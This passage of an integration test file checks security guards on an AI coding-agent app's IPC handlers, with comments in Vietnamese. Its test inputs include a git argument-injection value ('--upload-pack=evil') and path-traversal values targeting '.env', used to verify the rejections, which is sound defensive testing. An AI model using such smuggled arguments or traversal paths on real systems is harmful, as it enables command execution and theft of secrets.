      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'verify:run', 'p1', { files: ['.env'] }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })

    const verifyRes = await invokeAs(appEvent, 'verify:run', 'p1', {
      include_hunks: true,
      sections: ['doc_drift', 'taint_delta'],
      scope: 'session'
    })
    expect(verifyRes).toMatchObject({ ok: true, data: { scope: 'session' } })
    expect(JSON.stringify(verifyRes)).not.toContain('SUPER_SECRET_LEAK_123')
    const verifyData = dataOf<{ hunks: Array<{ file: string }> }>(verifyRes)
    expect(verifyData.hunks.map((x) => x.file)).toEqual(['src/pay.ts'])
  })

  it('M4.3-int: kiểm tra bảo mật prs:*, graph:ast-search (rewrite_preview) và agent:rollback-hunks', async () => {
    const shaA = 'a'.repeat(40)
    const shaB = 'b'.repeat(40)
    const digest = 'c'.repeat(64)

    // 1. PR triage, diff tour, mark hunk read (sender, projectId, ref/path/digest validation, lọc .env)
    expect(await invokeAs({}, 'prs:triage', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'prs:triage', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'prs:diff-tour', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'prs:diff-tour', 'p1', { baseSha: '--upload-pack=evil' }))
      .toMatchObject({ ok: false, error: { code: 'invalid_ref' } })
    expect(await invokeAs({}, 'prs:mark-hunk-read', 'p1', { repo_key: 'acme/demo', base_sha: shaA, head_sha: shaB, file_path: 'src/pay.ts', hunk_digest: digest, read: true }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'prs:mark-hunk-read', 'nope', { repo_key: 'acme/demo', base_sha: shaA, head_sha: shaB, file_path: 'src/pay.ts', hunk_digest: digest, read: true }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'prs:mark-hunk-read', 'p1', { repo_key: 'acme/demo', base_sha: shaA, head_sha: shaB, file_path: '../.env', hunk_digest: digest, read: true }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'prs:mark-hunk-read', 'p1', { repo_key: 'acme/demo', base_sha: shaA, head_sha: shaB, file_path: '.env', hunk_digest: digest, read: true }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })

    const triageRes = await invokeAs(appEvent, 'prs:triage', 'p1', { state: 'open' })
    expect(triageRes).toMatchObject({ ok: true })
    const triageData = dataOf<{ items: Array<{ pr: { files: string[] } }>; conflict_matrix: Array<{ shared_files: string[] }> }>(triageRes)
    expect(triageData.items[0].pr.files).toEqual(['src/pay.ts'])
    expect(triageData.conflict_matrix[0].shared_files).toEqual(['src/pay.ts'])

    const tourRes = await invokeAs(appEvent, 'prs:diff-tour', 'p1', 7, { goal: 'impact' })
    expect(tourRes).toMatchObject({ ok: true, data: { pr_number: 7 } })
    expect((dataOf<{ hunks: Array<{ file_path: string }> }>(tourRes)).hunks.map((x) => x.file_path)).toEqual(['src/pay.ts'])

    // 2. graph:ast-search (rewrite_preview): chặn protected_path & outside_project trên input và lọc output
    expect(await invokeAs(appEvent, 'graph:ast-search', 'p1', 'oldFn', { mode: 'rewrite_preview', action: 'rename', new_name: 'newFn', scope_files: ['.env'] }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'graph:ast-search', 'p1', 'oldFn', { mode: 'rewrite_preview', action: 'rename', new_name: 'newFn', scope_files: ['../escape.ts'] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:ast-search', 'p1', 'src/a.ts', { mode: 'rewrite_preview', action: 'move', move_to: '.env' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })

    const rpRes = await invokeAs(appEvent, 'graph:ast-search', 'p1', 'oldFn', { mode: 'rewrite_preview', action: 'rename', new_name: 'newFn', scope_files: ['src/pay.ts'] })
    expect(rpRes).toMatchObject({ ok: true })
    const rpData = dataOf<{ rewrite_preview: { hunks: Array<{ file: string }>; file_hashes_before: Record<string, unknown>; summary: { files_touched: number; hunks_count: number } } }>(rpRes)
    expect(rpData.rewrite_preview.hunks.map((x) => x.file)).toEqual(['src/pay.ts'])
    expect(Object.keys(rpData.rewrite_preview.file_hashes_before)).toEqual(['src/pay.ts'])
    expect(rpData.rewrite_preview.summary).toMatchObject({ files_touched: 1, hunks_count: 1 })

    // 3. agent:preview-hunk-rollback & agent:rollback-hunks (chặn ở ask/plan, kiểm sender & projectId & tham số)
    const taskId = '11111111-1111-4111-8111-111111111111'
    expect(await invokeAs({}, 'agent:preview-hunk-rollback', 'p1', taskId))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:preview-hunk-rollback', 'nope', taskId))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs({}, 'agent:rollback-hunks', 'p1', taskId, true))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:rollback-hunks', 'nope', taskId, true))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:rollback-hunks', 'p1', taskId, 'yes' as never))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    expect(await invokeAs(appEvent, 'agent:set-mode', 'p1', 'ask')).toMatchObject({ ok: true })
    expect(await invokeAs(appEvent, 'agent:rollback-hunks', 'p1', taskId, true, { hunkIds: ['src/pay.ts#0'] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden' } })

    expect(await invokeAs(appEvent, 'agent:set-mode', 'p1', 'plan')).toMatchObject({ ok: true })
    expect(await invokeAs(appEvent, 'agent:rollback-hunks', 'p1', taskId, true, { hunkIds: ['src/pay.ts#0'] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden' } })

    expect(await invokeAs(appEvent, 'agent:set-mode', 'p1', 'edit')).toMatchObject({ ok: true })
    expect(await invokeAs(appEvent, 'agent:rollback-hunks', 'p1', taskId, false, { hunkIds: ['src/pay.ts#0'] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden' } })
  })

  it('M5.1-int: kiểm tra bảo mật bảng/SQLite/archive, HTTP trace opt-in, debug snapshot, form, subagent off, voice và global:contracts', async () => {
    // 1. fs:list-tabular-tables, fs:inspect-tabular, files:inspect-archive
    expect(await invokeAs({}, 'fs:inspect-tabular', 'p1', { path: 'data/app.sqlite', format: 'sqlite' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'fs:inspect-tabular', 'nope', { path: 'data/app.sqlite', format: 'sqlite' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'fs:list-tabular-tables', 'nope', 'data/app.sqlite'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'fs:inspect-tabular', 'p1', { path: '.env', format: 'csv' }))
      .toMatchObject({ ok: false, error: { code: expect.stringMatching(/protected_path|bad_param/) } })
    expect(await invokeAs(appEvent, 'fs:inspect-tabular', 'p1', { path: '../.env', format: 'sqlite' }))
      .toMatchObject({ ok: false, error: { code: expect.stringMatching(/outside_project|bad_param|protected_path/) } })
    expect(await invokeAs({}, 'files:inspect-archive', 'p1', 'dist/app.zip'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'files:inspect-archive', 'nope', 'dist/app.zip'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'files:inspect-archive', 'p1', '.env'))
      .toMatchObject({ ok: false, error: { code: expect.stringMatching(/protected_path|bad_param/) } })
    expect(await invokeAs(appEvent, 'files:inspect-archive', 'p1', '../outside.zip'))
      .toMatchObject({ ok: false, error: { code: expect.stringMatching(/outside_project|bad_param/) } })

    writeFileSync(join(root, 'data.sqlite'), 'SQLite format 3\0')
    expect(await invokeAs(appEvent, 'fs:list-tabular-tables', 'p1', 'data.sqlite'))
      .toMatchObject({ ok: true, data: ['users'] })

    // 2. api-routes:observed-diff & api-routes:import-observed-trace
    mkdirSync(join(root, 'traces'), { recursive: true })
    writeFileSync(join(root, 'traces', 'sample.har'), '{"log":{"entries":[]}}')
    expect(await invokeAs({}, 'api-routes:import-observed-trace', 'p1', { file_path: 'traces/sample.har', opt_in: true }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'api-routes:import-observed-trace', 'nope', { file_path: 'traces/sample.har', opt_in: true }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'api-routes:observed-diff', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'api-routes:import-observed-trace', 'p1', { file_path: 'traces/sample.har', opt_in: false }))
      .toMatchObject({ ok: false, error: { code: 'opt_in_required' } })
    expect(await invokeAs(appEvent, 'api-routes:import-observed-trace', 'p1', { file_path: '.env', opt_in: true }))
      .toMatchObject({ ok: false, error: { code: expect.stringMatching(/protected_path|bad_param/) } })
    expect(await invokeAs(appEvent, 'api-routes:import-observed-trace', 'p1', { file_path: '../.env', opt_in: true }))
      .toMatchObject({ ok: false, error: { code: expect.stringMatching(/outside_project|bad_param/) } })
    expect(await invokeAs(appEvent, 'api-routes:import-observed-trace', 'p1', { run_id: 'run-1', file_path: 'traces/sample.har', opt_in: true }))
      .toMatchObject({ ok: true, data: { run_id: 'run-1', counts: { matched: 1 } } })

    // 3. agent:submit-form, agent:cancel-form, agent:list-background-tasks (P0-16), agent:voice-*
    expect(await invokeAs({}, 'agent:submit-form', 'p1', { requestId: 'req-1', sessionId: 'ses-1', answers: { q1: 'a' } }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:submit-form', 'nope', { requestId: 'req-1', sessionId: 'ses-1', answers: { q1: 'a' } }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:submit-form', 'p1', { requestId: 'req-1', sessionId: 'ses-1', answers: 'bad' }))
      .toMatchObject({ ok: false, error: { code: 'invalid_schema' } })
    expect(await invokeAs(appEvent, 'agent:submit-form', 'p1', { requestId: 'req-missing', sessionId: 'ses-1', answers: { q1: 'a' } }))
      .toMatchObject({ ok: false })
    expect(await invokeAs({}, 'agent:cancel-form', 'p1', { requestId: 'req-1', sessionId: 'ses-1' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })

    expect(await invokeAs({}, 'agent:list-background-tasks', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:list-background-tasks', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:list-background-tasks', 'p1'))
      .toMatchObject({ ok: true, data: { subagent_enabled: true } })

    expect(await invokeAs({}, 'agent:voice-transcribe', 'p1', { captureId: 'cap-1', mimeType: 'audio/webm', audioBase64: 'AAAA' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:voice-transcribe', 'nope', { captureId: 'cap-1', mimeType: 'audio/webm', audioBase64: 'AAAA' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:voice-transcribe', 'p1', { captureId: '../bad', mimeType: 'audio/webm', audioBase64: 'AAAA' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:voice-transcribe', 'p1', { captureId: 'cap-1', mimeType: '', audioBase64: '' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs({}, 'agent:voice-cancel-transcribe', 'cap-1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:voice-status', 'p1'))
      .toMatchObject({ ok: true, data: { local_only: true } })
    const origFetch = globalThis.fetch
    globalThis.fetch = vi.fn(async () => new Response(JSON.stringify({
      status: 'model_missing',
      deferred_unavailable: true,
      error_code: 'model_missing',
      message: 'Thiếu model faster-whisper cục bộ'
    }), { status: 200, headers: { 'Content-Type': 'application/json' } })) as unknown as typeof fetch
    try {
      expect(await invokeAs(appEvent, 'agent:voice-transcribe', 'p1', { captureId: 'cap-missing', mimeType: 'audio/webm', audioBase64: 'AAAA' }))
        .toMatchObject({
          ok: true,
          data: {
            status: 'model_missing',
            deferred_unavailable: true,
            error_code: 'model_missing',
            message: expect.stringContaining('Thiếu model faster-whisper cục bộ'),
            transcript: ''
          }
        })
    } finally {
      globalThis.fetch = origFetch
    }

    // Preview context M5 directives (@session.form never grants approval, @tasks.status keeps subagentEnabled: false)
    const m5Ctx = await invokeAs(appEvent, 'agent:preview-context', 'p1', [
      { kind: 'session_form' },
      { kind: 'tasks_status' },
      { kind: 'composer_draft', transcript: 'bản nháp' },
      { kind: 'view', viewId: 'debug-snapshot', title: '@debug.snapshot', summary: 'snap' }
    ])
    expect(m5Ctx).toMatchObject({ ok: true })
    const m5Text = JSON.stringify(dataOf(m5Ctx))
    expect(m5Text).toContain('@session.form')
    expect(m5Text).toContain('@tasks.status')
    expect(m5Text).toContain('@composer.draft')
    expect(m5Text).toContain('@debug.snapshot')

    // 4. global:contracts (sender, unknown_project, lọc .env)
    expect(await invokeAs({}, 'global:contracts', { projectIds: ['p1'] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'global:contracts', { projectIds: ['p1', 'nope'] }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    const gcRes = await invokeAs(appEvent, 'global:contracts', { projectIds: ['p1', 'p2'] })
    expect(gcRes).toMatchObject({ ok: true })
    expect(dataOf<{ items: Array<{ id: string }> }>(gcRes).items.map((x) => x.id)).toEqual(['c-safe'])

    // 5. debug:capture-snapshot (sender, projectId, 0 evaluate, readOnly)
    expect(await invokeAs({}, 'debug:capture-snapshot', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'debug:capture-snapshot', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'debug:capture-snapshot', 'p1', {}))
      .toMatchObject({ ok: true, data: { evaluate_invoked: 0, readOnly: true, invalidated: true } })
  })

  it('M5.2-int: kiểm tra bảo mật graph:batch-query (G041) và agent:tool-catalog / agent:query-studio-*', async () => {
    // 1. graph:batch-query: sender, unknown_project, forbidden tool (batch_query, remember, edit, shell), >10 steps, cypher/sql param, protected_path
    expect(await invokeAs({}, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'search', params: { query: 'auth' } }] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'nope', { steps: [{ id: 's1', tool: 'search', params: { query: 'auth' } }] }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'batch_query', params: {} }] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_tool' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'remember', params: {} }] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_tool' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'edit', params: {} }] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_tool' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: Array.from({ length: 11 }, (_, i) => ({ id: `s${i}`, tool: 'search', params: { query: 'x' } })) }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'search', params: { cypher: 'MATCH (n) RETURN n' } }] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'search', params: { sql: 'SELECT 1' } }] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:batch-query', 'p1', { steps: [{ id: 's1', tool: 'get_node', params: { file: '.env' } }] }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })

    const batchOk = await invokeAs(appEvent, 'graph:batch-query', 'p1', {
      steps: [
        { id: 's1', tool: 'search', params: { query: 'auth' } },
        { id: 's2', tool: 'get_node', params: { node_id: 'n1' }, depends_on: 's1', ref_field: 'id' }
      ],
      compact: true
    })
    expect(batchOk).toMatchObject({ ok: true, data: { truncated: false, steps: [{ id: 's1' }, { id: 's2' }] } })

    // 2. agent:tool-catalog & agent:query-studio-{list,save,delete} (P0-16 giữ subagentEnabled: false)
    expect(await invokeAs({}, 'agent:tool-catalog', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:tool-catalog', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    const catRes = await invokeAs(appEvent, 'agent:tool-catalog', 'p1')
    expect(catRes).toMatchObject({ ok: true, data: { subagentEnabled: true, metadataOnly: true } })
    const catSub = dataOf<{ tools: Array<{ name: string; effect: string; permission_label: string }> }>(catRes).tools.find((t) => t.name === 'subagent')
    expect(catSub).toMatchObject({ effect: 'read_only', permission_label: 'read_only' })

    expect(await invokeAs({}, 'agent:query-studio-list', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:query-studio-list', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:query-studio-save', 'p1', { name: 'bad', steps: [{ id: 's1', tool: 'remember', params: {} }] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:query-studio-save', 'p1', { name: 'bad-sql', steps: [{ id: 's1', tool: 'search', params: { sql: 'SELECT *' } }] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:query-studio-save', 'p1', { name: 'too-many', steps: Array.from({ length: 11 }, (_, i) => ({ id: `s${i}`, tool: 'search', params: { query: 'x' } })) }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    const savedTpl = await invokeAs(appEvent, 'agent:query-studio-save', 'p1', {
      name: 'Tìm điểm vào auth',
      steps: [{ id: 's1', tool: 'search', params: { query: 'auth' }, limit: 10 }]
    })
    expect(savedTpl).toMatchObject({ ok: true, data: { name: 'Tìm điểm vào auth', readOnly: true } })
    const tplId = dataOf<{ id: string }>(savedTpl).id
    const listed = await invokeAs(appEvent, 'agent:query-studio-list', 'p1')
    expect(listed).toMatchObject({ ok: true })
    expect(dataOf<Array<{ id: string }>>(listed).some((t) => t.id === tplId)).toBe(true)
    expect(await invokeAs(appEvent, 'agent:query-studio-delete', 'p1', tplId))
      .toMatchObject({ ok: true, data: { deleted: true } })
  })
})
